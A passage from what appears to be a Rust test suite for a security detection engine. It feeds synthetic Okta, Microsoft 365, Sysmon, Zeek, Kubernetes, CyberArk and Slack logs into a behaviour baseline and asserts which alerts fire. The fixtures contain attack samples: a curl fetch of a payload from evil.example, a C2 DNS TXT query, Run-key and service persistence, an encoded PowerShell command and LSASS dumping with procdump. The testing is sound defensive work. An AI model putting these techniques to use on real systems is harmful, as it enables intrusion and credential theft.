            "id.orig_p": 51001,
            "id.resp_h": "10.0.0.53",
            "id.resp_p": 53,
            "proto": "udp",
            "query": "api.company.example",
            "qtype_name": "A",
            "rcode_name": "NOERROR"
        })
        .to_string();
        warm.push(parse_vendor_event(
            "zeek_ocsf",
            "zeek_dns",
            &zeek_dns_a,
            ts + 200,
            seq,
        ));
        seq += 1;

        let delta = build_behavior_delta_from_records(
            &format!("native-warm-d{d}"),
            "t1",
            &warm,
            budget,
            0,
            true,
        );
        let _ = reducer.fold_delta(&delta);
    }

    // Live Day 3: fire EVERY native rc.4 fix via REAL parsers!
    let live_ts = base_ts + 3 * MS_PER_DAY;
    let mut live = Vec::new();

    // 1. OCSF 3007 User Management across Okta, M365, GitHub, Google Workspace + M365 6003 trailing dot!
    let okta_mfa_off = r#"{"uuid":"okta-3007-1","published":"2026-08-21T12:00:00.000Z","eventType":"user.mfa.factor.deactivate","severity":"WARN","actor":{"id":"00uA","type":"User","alternateId":"attacker.okta@example.com"},"client":{"ipAddress":"198.51.100.10"},"outcome":{"result":"SUCCESS"},"target":[{"id":"00uT","type":"User","alternateId":"cfo@example.com"}]}"#;
    live.push(parse_vendor_event("okta_ocsf", "okta", okta_mfa_off, live_ts + 10, seq));
    seq += 1;

    let m365_mfa_off = r#"{"CreationTime":"2026-08-21T12:00:10","Id":"m365-3007-1","Operation":"Disable strong authentication.","OrganizationId":"org-1","ResultStatus":"Succeeded","Workload":"AzureActiveDirectory","ClientIP":"198.51.100.11","UserId":"attacker.m365@example.com","Target":[{"ID":"cfo@example.com","Type":5}]}"#;
    live.push(parse_vendor_event("microsoft_365_ocsf", "microsoft_365", m365_mfa_off, live_ts + 20, seq));
    seq += 1;

    let m365_consent_dot = r#"{"CreationTime":"2026-08-21T12:00:20","Id":"m365-6003-dot","Operation":"Consent to application.","OrganizationId":"org-1","ResultStatus":"Succeeded","Workload":"AzureActiveDirectory","ClientIP":"198.51.100.12","ObjectId":"EvilApp","UserId":"attacker.consent@example.com","Target":[{"ID":"EvilApp","Type":1}]}"#;
    live.push(parse_vendor_event("microsoft_365_ocsf", "microsoft_365", m365_consent_dot, live_ts + 30, seq));
    seq += 1;

    let gh_2fa_off = r#"{"@timestamp":1787313600000,"_document_id":"gh-3007-1","action":"two_factor_authentication.disabled","actor":"attacker-gh","actor_id":777,"actor_ip":"198.51.100.13","user":"attacker-gh","user_id":777}"#;
    live.push(parse_vendor_event("github_audit_ocsf", "github_audit", gh_2fa_off, live_ts + 40, seq));
    seq += 1;

    let gh_pat_new = r#"{"@timestamp":1787313601000,"_document_id":"gh-3007-2","action":"personal_access_token.created","actor":"attacker-gh-pat","actor_id":778,"actor_ip":"198.51.100.14","user":"attacker-gh-pat","user_id":778}"#;
    live.push(parse_vendor_event("github_audit_ocsf", "github_audit", gh_pat_new, live_ts + 50, seq));
    seq += 1;

    let gws_admin_grant = r#"{"kind":"admin#reports#activity","id":{"time":"2026-08-21T12:00:50Z","uniqueQualifier":"-5234","applicationName":"admin","customerId":"C01"},"actor":{"email":"attacker.gws@example.com","profileId":"1145"},"ipAddress":"198.51.100.15","events":[{"type":"DELEGATED_ADMIN_SETTINGS","name":"GRANT_DELEGATED_ADMIN_PRIVILEGES","parameters":[{"name":"USER_EMAIL","value":"backdoor@example.com"},{"name":"PRIVILEGE_NAME","value":"SUPER_ADMIN"}]}]}"#;
    live.push(parse_vendor_event("google_workspace_ocsf", "gws_admin", gws_admin_grant, live_ts + 60, seq));
    seq += 1;

    // 2. OCSF 201002 Registry Value Set (Sysmon EID 13) + repeat OneDrive + 201004 Windows Service (7045)!
    let sysmon_reg_evil = json!({
        "event_id": 13,
        "computer": "ws-01",
        "timestamp": "2026-08-21T12:01:00Z",
        "event_data": {
            "UtcTime": "2026-08-21 12:01:00.000",
            "User": "CORP\\alice",
            "Image": "C:\\Windows\\System32\\reg.exe",
            "TargetObject": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\EvilBackdoor",
            "Details": "C:\\Users\\Public\\beacon.exe"
        }
    })
    .to_string();
    live.push(parse_vendor_event("windows_sysmon_ocsf", "windows_sysmon", &sysmon_reg_evil, live_ts + 100, seq));
    seq += 1;

    let sysmon_reg_repeat = json!({
        "event_id": 13,
        "computer": "ws-01",
        "timestamp": "2026-08-21T12:01:05Z",
        "event_data": {
            "UtcTime": "2026-08-21 12:01:05.000",
            "User": "CORP\\alice",
            "Image": "C:\\Users\\alice\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe",
            "TargetObject": "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDrive",
            "Details": "C:\\Users\\alice\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe /background"
        }
    })
    .to_string();
    live.push(parse_vendor_event("windows_sysmon_ocsf", "windows_sysmon", &sysmon_reg_repeat, live_ts + 110, seq));
    seq += 1;

    let win_svc_evil = r#"<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Service Control Manager"/><EventID>7045</EventID><Level>4</Level><TimeCreated SystemTime="2026-08-21T12:01:20.000Z"/><EventRecordID>101</EventRecordID><Channel>System</Channel><Computer>ws-01</Computer></System><EventData><Data Name="ServiceName">EvilPersistSvc</Data><Data Name="ImagePath">C:\Windows\Temp\stage9912.exe -enc AAAA</Data><Data Name="AccountName">LocalSystem</Data></EventData></Event>"#;
    live.push(parse_vendor_event("windows_event_xml_ocsf", "windows_event", win_svc_evil, live_ts + 120, seq));
    seq += 1;

    // 3. K8s real `create pods` privileged vs ordinary pod!
    let k8s_priv_pod = r#"{"kind":"Event","apiVersion":"audit.k8s.io/v1","level":"RequestResponse","auditID":"k8s-priv-1","stage":"ResponseComplete","requestURI":"/api/v1/namespaces/prod/pods","verb":"create","user":{"username":"attacker-k8s@example.com"},"sourceIPs":["10.0.0.8"],"userAgent":"kubectl/v1.29.0","objectRef":{"resource":"pods","namespace":"prod","name":"node-escape","apiVersion":"v1"},"requestObject":{"spec":{"hostPID":true,"containers":[{"name":"sh","securityContext":{"privileged":true}}]}},"responseStatus":{"code":201},"requestReceivedTimestamp":"2026-08-21T12:02:00.000000Z"}"#;
    live.push(parse_vendor_event("kubernetes_audit_ocsf", "kubernetes_audit", k8s_priv_pod, live_ts + 200, seq));
    seq += 1;

    let k8s_normal_pod = r#"{"kind":"Event","apiVersion":"audit.k8s.io/v1","level":"RequestResponse","auditID":"k8s-norm-1","stage":"ResponseComplete","requestURI":"/api/v1/namespaces/prod/pods","verb":"create","user":{"username":"normal-k8s@example.com"},"sourceIPs":["10.0.0.9"],"userAgent":"kubectl/v1.29.0","objectRef":{"resource":"pods","namespace":"prod","name":"web-1","apiVersion":"v1"},"requestObject":{"spec":{"containers":[{"name":"nginx"}]}},"responseStatus":{"code":201},"requestReceivedTimestamp":"2026-08-21T12:02:10.000000Z"}"#;
    live.push(parse_vendor_event("kubernetes_audit_ocsf", "kubernetes_audit", k8s_normal_pod, live_ts + 210, seq));
    seq += 1;

    // 4. Zeek 4003 DNS rare query type (TXT) -> must attribute to 10.10.20.30, NOT zeek-sensor-01!
    let zeek_dns_txt = json!({
        "_path": "dns",
        "ts": (live_ts / 1000) as f64 + 30.0,
        "uid": "CrareTxt1",
        "node": "zeek-sensor-01",
        "id.orig_h": "10.10.20.30",
        "id.orig_p": 51999,
        "id.resp_h": "10.0.0.53",
        "id.resp_p": 53,
        "proto": "udp",
        "query": "payload.c2.evil.example",
        "qtype_name": "TXT",
        "rcode_name": "NOERROR"
    })
    .to_string();
    live.push(parse_vendor_event("zeek_ocsf", "zeek_dns", &zeek_dns_txt, live_ts + 300, seq));
    seq += 1;

    // 5. Linux & macOS persistence paths + negative control `/opt/app/startup/init.py`!
    for (host, path) in [
        ("lnx-01", "/etc/crontab"),
        ("mac-01", "/Users/alice/Library/LaunchAgents/com.evil.agent.plist"),
        ("lnx-01", "/opt/myapp/startup/init.py"),
    ] {
        let f_rec = OcsfRecord {
            id: nano_spool::types::mint_uuidv8(live_ts + 400 + seq as i64, 1001, 1, seq),
            event_time_ms: live_ts + 400 + seq as i64,
            ingest_time_ms: live_ts + 900 + seq as i64,
            class_uid: 1001,
            ocsf_version: nano_spool::types::OcsfVersion::V1_10,
            source_type_id: deterministic_source_type_id("edr_file"),
            source_type: "edr_file".to_string(),
            payload: json!({
                "class_uid": 1001,
                "activity_id": 1,
                "device": { "hostname": host },
                "file": { "path": path }
            }),
            wire_bytes: 128,
            matched_rule_ids: Vec::new(),
        };
        live.push(f_rec);
        seq += 1;
    }

    // 6. Sysmon EID 10 ProcessAccess (`1007`, `activity_id=3`) -> MUST NOT pollute HostParentChild!
    let sysmon_eid10 = json!({
        "event_id": 10,
        "computer": "ws-01",
        "timestamp": "2026-08-21T12:04:00Z",
        "event_data": {
            "UtcTime": "2026-08-21 12:04:00.000",
            "SourceImage": "C:\\Tools\\procdump.exe",
            "TargetImage": "C:\\Windows\\System32\\lsass.exe",
            "SourceProcessId": 4444,
            "TargetProcessId": 600,
            "GrantedAccess": "0x1010"
        }
    })
    .to_string();
    let eid10_rec = parse_vendor_event("windows_sysmon_ocsf", "windows_sysmon", &sysmon_eid10, live_ts + 500, seq);
    seq += 1;
    let eid10_delta = build_behavior_delta_from_records("eid10-only", "t1", &[eid10_rec], budget, 0, false);
    assert!(
        eid10_delta.edges.is_empty(),
        "Sysmon EID 10 ProcessAccess (1007 activity_id=3) must NOT emit HostProcess/HostParentChild edges: {:?}",
        eid10_delta.edges
    );

    // 7. 0.0.0.0 & 127.0.0.1 failed auths across 25 users -> MUST NOT trigger password spray!
    for i in 0..25u64 {
        let ip = if i % 2 == 0 { "0.0.0.0" } else { "127.0.0.1" };
        live.push(OcsfRecord {
            id: nano_spool::types::mint_uuidv8(live_ts + 600 + i as i64, 3002, 1, seq),
            event_time_ms: live_ts + 600 + i as i64,
            ingest_time_ms: live_ts + 1100 + i as i64,
            class_uid: 3002,
            ocsf_version: nano_spool::types::OcsfVersion::V1_10,
            source_type_id: deterministic_source_type_id("okta"),
            source_type: "okta".to_string(),
            payload: json!({
                "class_uid": 3002,
                "status_id": 2,
                "user": { "name": format!("user{i}@example.com") },
                "src_endpoint": { "ip": ip }
            }),
            wire_bytes: 128,
            matched_rule_ids: Vec::new(),
        });
        seq += 1;
    }

    let delta = build_behavior_delta_from_records("native-live-d3", "t1", &live, budget, 0, false);
    let devs = reducer.fold_delta(&delta);

    // Verify all 3007 + M365 trailing-dot + K8s `create pods` CloudPrivilegedOp detections!
    for expected_subj in [
        "attacker.okta@example.com",
        "attacker.m365@example.com",
        "attacker.consent@example.com",
        "attacker-gh",
        "attacker-gh-pat",
        "attacker.gws@example.com",
        "attacker-k8s@example.com",
    ] {
        assert!(
            devs.iter().any(|d| d.relation == BehaviorRelation::CloudPrivilegedOp
                && d.subject == expected_subj
                && !d.shadow),
            "expected non-shadow CloudPrivilegedOp for {expected_subj}; got={devs:#?}"
        );
    }
    assert!(
        !devs.iter().any(|d| d.relation == BehaviorRelation::CloudPrivilegedOp
            && d.subject == "normal-k8s@example.com"),
        "ordinary non-privileged K8s `create pods` must NOT trigger CloudPrivilegedOp"
    );

    // Verify 201002 Set + reg_value.name join + repeat suppression + 201004 Windows Service!
    assert!(
        devs.iter().any(|d| d.relation == BehaviorRelation::RegistryHostPersistence
            && d.subject == "ws-01"
            && d.object == r"reg:\currentversion\run\evilbackdoor"
            && !d.shadow),
        "Sysmon EID 13 (201002 Set) must emit reg:\\currentversion\\run\\evilbackdoor"
    );
    assert!(
        !devs.iter().any(|d| d.relation == BehaviorRelation::RegistryHostPersistence
            && d.object.contains("onedrive")),
        "Baseline OneDrive Run value must NOT re-fire!"
    );
    assert!(
        devs.iter().any(|d| d.relation == BehaviorRelation::RegistryHostPersistence
            && d.subject == "ws-01"
            && d.object.starts_with("win_svc:evilpersistsvc|")
            && !d.shadow),
        "Windows 7045 (201004) must emit win_svc:evilpersistsvc|..."
    );

    // Verify Zeek 4003 sensor-collapse guard!
    assert!(
        devs.iter().any(|d| d.relation == BehaviorRelation::DnsHostRareQueryType
            && d.subject == "10.10.20.30"
            && d.object == "txt"),
        "Zeek 4003 DNS must attribute to 10.10.20.30, NOT zeek-sensor-01"
    );
    assert!(
        !devs.iter().any(|d| d.subject == "zeek-sensor-01"),
        "zeek-sensor-01 must NEVER become the baselined subject for private-IP Zeek 4003 flows!"
    );

    // Verify Linux/macOS persistence + tightened `/startup/`!
    assert!(
        devs.iter().any(|d| d.relation == BehaviorRelation::FileHostSensitiveOrBurst
            && d.subject == "lnx-01"
            && d.object.contains("/etc/crontab")),
        "/etc/crontab must trigger FileHostSensitiveOrBurst"
    );
    assert!(
        devs.iter().any(|d| d.relation == BehaviorRelation::FileHostSensitiveOrBurst
            && d.subject == "mac-01"
            && d.object.contains("/library/launchagents/com.evil.agent.plist")),
        "macOS LaunchAgents must trigger FileHostSensitiveOrBurst"
    );
    assert!(
        !devs.iter().any(|d| d.object.contains("init.py")),
        "Linux /opt/myapp/startup/init.py must NOT trigger Windows Startup persistence!"
    );

    // Verify 0.0.0.0/127.0.0.1 auth IP guard!
    assert!(
        !devs.iter().any(|d| d.relation == BehaviorRelation::AuthPasswordSpray),
        "0.0.0.0 and 127.0.0.1 sentinel IPs must NEVER trigger AuthPasswordSpray!"
    );
}

#[test]
fn rc5_opt_in_starter_packs_and_maturity_dimensions_end_to_end() {
    let packs = load_bundled_starter_packs();
    let opt_in_slugs = [
        "pam_vault_secret_retrieval_burst",
        "gcp_bigquery_export_burst",
        "slack_file_export_burst",
    ];
    let defs_wire: Vec<CustomBaselineDefinitionWire> = opt_in_slugs
        .iter()
        .map(|slug| {
            let p = packs
                .get(*slug)
                .unwrap_or_else(|| panic!("missing starter pack {slug}"));
            assert!(!p.default_enabled, "{slug} should default_enabled: false");
            CustomBaselineDefinitionWire {
                slug: p.slug.clone(),
                version: 1,
                name: p.name.clone(),
                family: p.family.clone(),
                mode: p.mode,
                privileged: p.privileged,
                enabled: true,
                shadow: p.default_shadow,
                spec: p.spec.clone(),
            }
        })
        .collect();

    let payload = SpoolBaselineDefinitionsPayload {
        revision: 1,
        tenants: vec![TenantBaselineDefinitionsPayload {
            tenant_id: "t1".to_string(),
            builtin_overrides: Vec::new(),
            tier0_subjects: Vec::new(),
            definitions: defs_wire,
        }],
    };
    let (compiled, report) =
        CompiledBaselineDefinitions::compile(payload).expect("opt-in rc.5 packs compile");
    assert!(
        report.rejected_definitions.is_empty(),
        "rejected opt-in rc.5 packs: {:?}",
        report.rejected_definitions
    );
    let compiled = Arc::new(compiled);

    let budget = RuntimeResourceBudget::for_testing(4 * nano_budget::GIB, 4).behavior_ledger_budget();
    let mut reducer = BehaviorLedgerReducer::new(BehaviorLedgerConfig {
        budget,
        ..Default::default()
    })
    .with_baseline_definitions(Arc::new(ArcSwap::from(Arc::clone(&compiled))));

    // 2026-08-18 is Tuesday 12:00:00 UTC. Warming 14 consecutive days (Days 0..=13) at 12:00 UTC
    // establishes every day-of-week hour 12 slot twice (`seen_2x_popcount == 7 <= 96`) so Day 14
    // at 03:00 UTC sits outside the ±1h DST circadian margin!
    let base_ts = Utc
        .with_ymd_and_hms(2026, 8, 18, 12, 0, 0)
        .unwrap()
        .timestamp_millis();
    let mut seq = 1u64;

    for d in 0..14i64 {
        let ts = base_ts + d * MS_PER_DAY;
        let mut warm = Vec::new();

        // A. Global-subject tenure warmup for `vault.user` via Okta auth ONLY (0 prior CyberArk days!)
        //    AND circadian 12:00 UTC habitual slot warmup for `alice.circadian@example.com`!
        for (uname, app_name) in [
            ("vault.user", "CorpPortal"),
            ("alice.circadian@example.com", "Slack"),
        ] {
            let okta_warm = json!({
                "uuid": format!("okta-w-{d}-{uname}"),
                "published": "2026-08-18T12:00:00.000Z",
                "eventType": "user.authentication.sso",
                "severity": "INFO",
                "actor": { "id": format!("u-{uname}"), "type": "User", "alternateId": uname },
                "client": { "ipAddress": "198.51.100.10" },
                "outcome": { "result": "SUCCESS" },
                "target": [{ "id": "app1", "type": "AppInstance", "displayName": app_name }]
            })
            .to_string();
            warm.push(parse_vendor_event("okta_ocsf", "okta", &okta_warm, ts + 100, seq));
            seq += 1;
        }

        // B. GCP BigQuery + Slack normal baseline (2 ops/day on Days 0..=3 is plenty, keep every day simple).
        if d < 4 {
            for i in 0..2 {
                let bq_warm = json!({
                    "timestamp": "2026-08-18T12:00:00Z",
                    "insertId": format!("bq-w-{d}-{i}"),
                    "protoPayload": {
                        "serviceName": "bigquery.googleapis.com",
                        "methodName": "google.cloud.bigquery.v2.JobService.InsertJob",
                        "authenticationInfo": { "principalEmail": "analyst@corp.example" },
                        "requestMetadata": { "callerIp": "198.51.100.20" },
                        "status": { "code": 0 }
                    }
                })
                .to_string();
                warm.push(parse_vendor_event(
                    "gcp_audit_ocsf",
                    "gcp_audit",
                    &bq_warm,
                    ts + 200 + i * 500,
                    seq,
                ));
                seq += 1;

                let slack_warm = json!({
                    "action": "file_downloaded",
                    "date_create": (ts / 1000) + i,
                    "actor": { "user": { "email": "slack.user@corp.example", "id": "U100" } },
                    "entity": { "file": { "id": format!("F{d}{i}"), "name": "notes.pdf" } }
                })
                .to_string();
                warm.push(parse_vendor_event(
                    "slack_audit_ocsf",
                    "slack_audit",
                    &slack_warm,
                    ts + 300 + i * 500,
                    seq,
                ));
                seq += 1;
            }
        }

        // C. Cohort-damping warmup: 5 workstations (`ws-fin-01..05`) run `powershell.exe` + `notepad.exe`,
        //    `ws-fin-06` runs only `notepad.exe`, while 35 servers (`srv-db-01..35`) and Domain Controller
        //    `dc-01` run ONLY `svchost.exe` (5/42 = 11.9% < 15% global, 5/6 = 83% in `ws-<A>-<N>` cohort!).
        if d < 4 {
            for idx in 1..=6u32 {
                let imgs: &[&str] = if idx <= 5 {
                    &[
                        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                        "C:\\Windows\\System32\\notepad.exe",
                    ]
                } else {
                    &["C:\\Windows\\System32\\notepad.exe"]
                };
                for proc_img in imgs {
                    let ws_proc = json!({
                        "event_id": 1,
                        "computer": format!("ws-fin-{idx:02}"),
                        "timestamp": "2026-08-18T12:00:00Z",
                        "event_data": {
                            "Image": proc_img,
                            "ParentImage": "C:\\Windows\\explorer.exe",
                            "CommandLine": proc_img,
                            "User": "CORP\\finuser",
                            "ProcessId": 1000 + idx
                        }
                    })
                    .to_string();
                    warm.push(parse_vendor_event(
                        "windows_sysmon_ocsf",
                        "windows_sysmon",
                        &ws_proc,
                        ts + 400 + (idx as i64) * 50,
                        seq,
                    ));
                    seq += 1;
                }
            }
            for idx in 1..=35u32 {
                let srv_proc = json!({
                    "event_id": 1,
                    "computer": format!("srv-db-{idx:02}"),
                    "timestamp": "2026-08-18T12:00:00Z",
                    "event_data": {
                        "Image": "C:\\Windows\\System32\\svchost.exe",
                        "ParentImage": "C:\\Windows\\System32\\services.exe",
                        "CommandLine": "svchost.exe -k netsvcs",
                        "User": "NT AUTHORITY\\SYSTEM",
                        "ProcessId": 800 + idx
                    }
                })
                .to_string();
                warm.push(parse_vendor_event(
                    "windows_sysmon_ocsf",
                    "windows_sysmon",
                    &srv_proc,
                    ts + 700 + (idx as i64) * 5,
                    seq,
                ));
                seq += 1;
            }
            let dc_proc = json!({
                "event_id": 1,
                "computer": "dc-01",
                "timestamp": "2026-08-18T12:00:00Z",
                "event_data": {
                    "Image": "C:\\Windows\\System32\\svchost.exe",
                    "ParentImage": "C:\\Windows\\System32\\services.exe",
                    "CommandLine": "svchost.exe -k netsvcs",
                    "User": "NT AUTHORITY\\SYSTEM",
                    "ProcessId": 900
                }
            })
            .to_string();
            warm.push(parse_vendor_event(
                "windows_sysmon_ocsf",
                "windows_sysmon",
                &dc_proc,
                ts + 950,
                seq,
            ));
            seq += 1;
        }

        // D. Cadence + Sequence warmup on `ws-cadence-01`: warm 9 slow `whoami.exe -> notepad.exe`
        //    pairs/day across 8 days (`from_total[recon] = 72 >= 64`, 45s gaps so `max_distinct_60s <= 2`
        //    and cadence never marks `ws-cadence-01` as a machine bot!), plus ephemeral K8s pod warmup
        //    (`payments-api-7f9d8c5b4a-x2k{d}p.prod.svc.cluster.local`).
        if d < 8 {
            for k in 0..9i64 {
                let pair_ts = ts + 1_000 + k * 120_000;
                let p1 = json!({
                    "event_id": 1,
                    "computer": "ws-cadence-01",
                    "timestamp": "2026-08-18T12:00:00Z",
                    "event_data": {
                        "Image": "C:\\Windows\\System32\\whoami.exe",
                        "ParentImage": "C:\\Windows\\System32\\cmd.exe",
                        "CommandLine": "whoami.exe",
                        "User": "CORP\\bob",
                        "ProcessId": 2001 + k
                    }
                })
                .to_string();
                let p2 = json!({
                    "event_id": 1,
                    "computer": "ws-cadence-01",
                    "timestamp": "2026-08-18T12:00:45Z",
                    "event_data": {
                        "Image": "C:\\Windows\\System32\\notepad.exe",
                        "ParentImage": "C:\\Windows\\explorer.exe",
                        "CommandLine": "notepad.exe",
                        "User": "CORP\\bob",
                        "ProcessId": 2101 + k
                    }
                })
                .to_string();
                warm.push(parse_vendor_event(
                    "windows_sysmon_ocsf",
                    "windows_sysmon",
                    &p1,
                    pair_ts,
                    seq,
                ));
                seq += 1;
                warm.push(parse_vendor_event(
                    "windows_sysmon_ocsf",
                    "windows_sysmon",
                    &p2,
                    pair_ts + 45_000,
                    seq,
                ));
                seq += 1;
            }

            let pod_host = format!("payments-api-7f9d8c5b4a-x2k{d}p.prod.svc.cluster.local");
            let pod_proc = json!({
                "event_id": 1,
                "computer": pod_host,
                "timestamp": "2026-08-18T12:02:00Z",
                "event_data": {
                    "Image": "/usr/bin/java",
                    "ParentImage": "/sbin/init",
                    "CommandLine": "java -jar app.jar",
                    "User": "app",
                    "ProcessId": 3001
                }
            })
            .to_string();
            warm.push(parse_vendor_event("windows_sysmon_ocsf", "windows_sysmon", &pod_proc, ts + 2_000, seq));
            seq += 1;
        }

        let delta = build_behavior_delta_from_records_with_defs(
            &format!("rc5-warm-d{d}"),
            "t1",
            &warm,
            budget,
            0,
            true,
            Some(Arc::clone(&compiled)),
        );
        let _ = reducer.fold_delta(&delta);
    }

    // Live Day 14 at 03:00:00 UTC (9 hours away from habitual 12:00 UTC!)
    let live_ts = Utc
        .with_ymd_and_hms(2026, 9, 1, 3, 0, 0)
        .unwrap()
        .timestamp_millis();
    let mut live = Vec::new();

    // 1. `pam_vault_secret_retrieval_burst` via CyberArk (FIRST-EVER CyberArk activity for `vault.user`,
    //    succeeding immediately because `tenure_scope: global_subject` inherits 14 active days from Okta!)
    for i in 0..20 {
        let ca_raw = json!({
            "action": "Retrieve password",
            "user": "vault.user",
            "target_user": format!("svc-prod-{i}"),
            "src": "10.0.5.12",
            "safe": "ProdSecrets",
            "timestamp": live_ts + i * 500
        })
        .to_string();
        live.push(parse_vendor_event(
            "cyberark_ocsf",
            "cyberark",
            &ca_raw,
            live_ts + 100 + i * 500,
            seq,
        ));
        seq += 1;
    }

    // 2. `gcp_bigquery_export_burst` via GCP Audit (25 export jobs in 1 hour vs 2/day baseline!)
    for i in 0..25 {
        let bq_raw = json!({
            "timestamp": "2026-09-01T03:01:00Z",
            "insertId": format!("bq-burst-{i}"),
            "protoPayload": {
                "serviceName": "bigquery.googleapis.com",
                "methodName": "google.cloud.bigquery.v2.JobService.InsertJob",
                "authenticationInfo": { "principalEmail": "analyst@corp.example" },
                "requestMetadata": { "callerIp": "198.51.100.20" },
                "status": { "code": 0 }
            }
        })
        .to_string();
        live.push(parse_vendor_event(
            "gcp_audit_ocsf",
            "gcp_audit",
            &bq_raw,
            live_ts + 15_000 + i * 400,
            seq,
        ));
        seq += 1;
    }

    // 3. `slack_file_export_burst` via Slack Audit (25 file_downloaded events in 1 hour vs 2/day baseline!)
    for i in 0..25 {
        let slack_raw = json!({
            "action": "file_downloaded",
            "date_create": (live_ts / 1000) + 30 + i,
            "actor": { "user": { "email": "slack.user@corp.example", "id": "U100" } },
            "entity": { "file": { "id": format!("FEXFIL{i}"), "name": format!("dump_{i}.csv") } }
        })
        .to_string();
        live.push(parse_vendor_event(
            "slack_audit_ocsf",
            "slack_audit",
            &slack_raw,
            live_ts + 30_000 + i * 400,
            seq,
        ));
        seq += 1;
    }

    // 4. Temporal Off-Hours Privileged (`TemporalOffHoursPriv`): `alice.circadian@example.com`
    //    hits Okta SSO at 03:00 UTC (outside her habitual 12:00 UTC ±1h circadian window)!
    let okta_off_hours = json!({
        "uuid": "okta-off-hours-1",
        "published": "2026-09-01T03:02:00.000Z",
        "eventType": "user.authentication.sso",
        "severity": "INFO",
        "actor": { "id": "u-alice.circadian@example.com", "type": "User", "alternateId": "alice.circadian@example.com" },
        "client": { "ipAddress": "198.51.100.10" },
        "outcome": { "result": "SUCCESS" },
        "target": [{ "id": "app1", "type": "AppInstance", "displayName": "Slack" }]
    })
    .to_string();
    live.push(parse_vendor_event(
        "okta_ocsf",
        "okta",
        &okta_off_hours,
        live_ts + 45_000,
        seq,
    ));
    seq += 1;

    // 5. Cohort-scoped damping: Domain Controller `dc-01` runs `powershell.exe` for the FIRST time!
    //    Even though 10 `ws-fin-*` workstations run it daily, `dc-01` is in cohort `dc-<n>`, so it
    //    MUST NOT be damped by the workstation cohort and MUST stamp `deviation.cohort_id`!
    let dc_ps = json!({
        "event_id": 1,
        "computer": "dc-01",
        "timestamp": "2026-09-01T03:03:00Z",
        "event_data": {
            "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "ParentImage": "C:\\Windows\\System32\\cmd.exe",
            "CommandLine": "powershell.exe -enc AAAA",
            "User": "CORP\\admin",
            "ProcessId": 4999
        }
    })
    .to_string();
    live.push(parse_vendor_event(
        "windows_sysmon_ocsf",
        "windows_sysmon",
        &dc_ps,
        live_ts + 50_000,
        seq,
    ));
    seq += 1;

    // 6. Ephemeral workload folding: brand-new pod `payments-api-6d8f9c7b54-z9q8r.prod.svc.cluster.local`
    //    folds into warmed subject `payments-api` and immediately flags novel `curl` execution!
    let pod_novel = json!({
        "event_id": 1,
        "computer": "payments-api-6d8f9c7b54-z9q8r.prod.svc.cluster.local",
        "timestamp": "2026-09-01T03:04:00Z",
        "event_data": {
            "Image": "/usr/bin/curl",
            "ParentImage": "/usr/bin/java",
            "CommandLine": "curl https://evil.example/payload.sh",
            "User": "app",
            "ProcessId": 3999
        }
    })
    .to_string();
    live.push(parse_vendor_event(
        "windows_sysmon_ocsf",
        "windows_sysmon",
        &pod_novel,
        live_ts + 55_000,
        seq,
    ));
    seq += 1;

    // 7. Cadence automation burst (`CadenceAutomationBurst`) + Sequence transition (`SequenceTransitionRare`):
    //    On `ws-cadence-01`, fire 12 rapid distinct binaries spaced exactly 1000ms apart (CV ~ 0.0),
    //    starting with `whoami.exe` (recon) and ending with EID 10 LSASS access (`SEQ_STATE_CRED_FILE`)!
    let burst_bins = [
        "whoami.exe",
        "nltest.exe",
        "net.exe",
        "ipconfig.exe",
        "arp.exe",
        "route.exe",
        "systeminfo.exe",
        "tasklist.exe",
        "quser.exe",
        "netstat.exe",
        "hostname.exe",
        "dsquery.exe",
    ];
    for (idx, bin) in burst_bins.iter().enumerate() {
        let p_burst = json!({
            "event_id": 1,
            "computer": "ws-cadence-01",
            "timestamp": "2026-09-01T03:05:00Z",
            "event_data": {
                "Image": format!("C:\\Windows\\System32\\{bin}"),
                "ParentImage": "C:\\Windows\\System32\\cmd.exe",
                "CommandLine": bin,
                "User": "CORP\\bob",
                "ProcessId": 5000 + idx
            }
        })
        .to_string();
        live.push(parse_vendor_event(
            "windows_sysmon_ocsf",
            "windows_sysmon",
            &p_burst,
            live_ts + 60_000 + (idx as i64) * 1_000,
            seq,
        ));
        seq += 1;
    }
    // Follow recon directly with Sysmon EID 10 LSASS access -> curated kill-chain `recon -> cred_file`!
    let lsass_seq = json!({
        "event_id": 10,
        "computer": "ws-cadence-01",
        "timestamp": "2026-09-01T03:05:20Z",
        "event_data": {
            "SourceImage": "C:\\Tools\\procdump.exe",
            "TargetImage": "C:\\Windows\\System32\\lsass.exe",
            "SourceProcessId": 5555,
            "TargetProcessId": 600,
            "GrantedAccess": "0x1010"
        }
    })
    .to_string();
    live.push(parse_vendor_event(
        "windows_sysmon_ocsf",
        "windows_sysmon",
        &lsass_seq,
        live_ts + 75_000,
        seq,
    ));

    let live_delta = build_behavior_delta_from_records_with_defs(
        "rc5-live-d14",
        "t1",
        &live,
        budget,
        0,
        false,
        Some(Arc::clone(&compiled)),
    );
    let devs = reducer.fold_delta(&live_delta);

    // 1. All 3 opt-in starter packs matched real VRL parser output and emitted deviations!
    for slug in opt_in_slugs {
        assert!(
            devs.iter().any(|d| d.definition_id.as_deref() == Some(slug)),
            "expected opt-in starter pack `{slug}` to emit a deviation on real parser output; got={:?}",
            devs.iter()
                .filter_map(|d| d.definition_id.as_deref())
                .collect::<Vec<_>>()
        );
    }

    // 2. Ephemeral K8s pod folded cleanly into `payments-api` and alerted on novel `curl`!
    assert!(
        devs.iter().any(|d| d.relation == BehaviorRelation::HostProcess
            && d.subject == "payments-api"
            && d.object == "curl"),
        "ephemeral K8s pod FQDN must fold to `payments-api` and flag novel `curl`; got={:?}",
        devs.iter()
            .filter(|d| d.subject.contains("payments"))
            .collect::<Vec<_>>()
    );

    // 3. Cohort-scoped damping protected `dc-01` from workstation `powershell.exe` prevalence!
    let dc_dev = devs
        .iter()
        .find(|d| {
            d.relation == BehaviorRelation::HostProcess
                && d.subject == "dc-01"
                && d.object == "powershell.exe"
        })
        .expect("dc-01 novel powershell.exe must NOT be damped by ws-fin-* cohort!");
    let dc_ocsf = dc_dev.to_ocsf_record(1, 1);
    assert_eq!(
        dc_ocsf.payload["deviation"]["cohort_id"],
